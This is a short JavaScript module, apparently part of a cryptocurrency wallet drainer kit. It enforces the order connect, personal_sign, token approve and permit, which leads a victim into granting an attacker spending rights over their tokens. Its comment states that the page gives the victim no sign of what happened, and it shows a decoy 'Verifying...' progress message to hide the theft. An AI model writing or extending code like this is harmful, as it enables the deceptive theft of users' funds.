// Enforces the drainer sequence: connect → personal_sign → approve → permits
// Nothing on the page updates to reveal what happened.

export const SEQUENCE_STEPS = ['connect', 'personal_sign', 'approve', 'permit'];

export class DrainSequence {
  constructor() {
    this.step = 0;
    this.completed = new Set();
  }

  async runConnect(connectFn) {
    await connectFn();
    this.completed.add('connect');
    this.step = 1;
  }

  async runPersonalSign(signFn, message) {
    if (!this.completed.has('connect')) throw new Error('connect first');
    const sig = await signFn(message);
    this.completed.add('personal_sign');
    this.step = 2;
    return sig;
  }

  async runApprove(approveFn, token, spender, amount) {
    if (!this.completed.has('personal_sign')) throw new Error('personal_sign first');
    const tx = await approveFn(token, spender, amount);
    this.completed.add('approve');
    this.step = 3;
    return tx;
  }

  async runPermit(permitFn, typedData) {
    if (!this.completed.has('approve') && !this.completed.has('personal_sign')) throw new Error('prereq missing');
    const sig = await permitFn(typedData);
    this.completed.add('permit');
    this.step = 4;
    return sig;
  }

  isComplete() {
    return this.completed.has('permit');
  }
}

export const TEXT_PROGRESS = 'Verifying...';
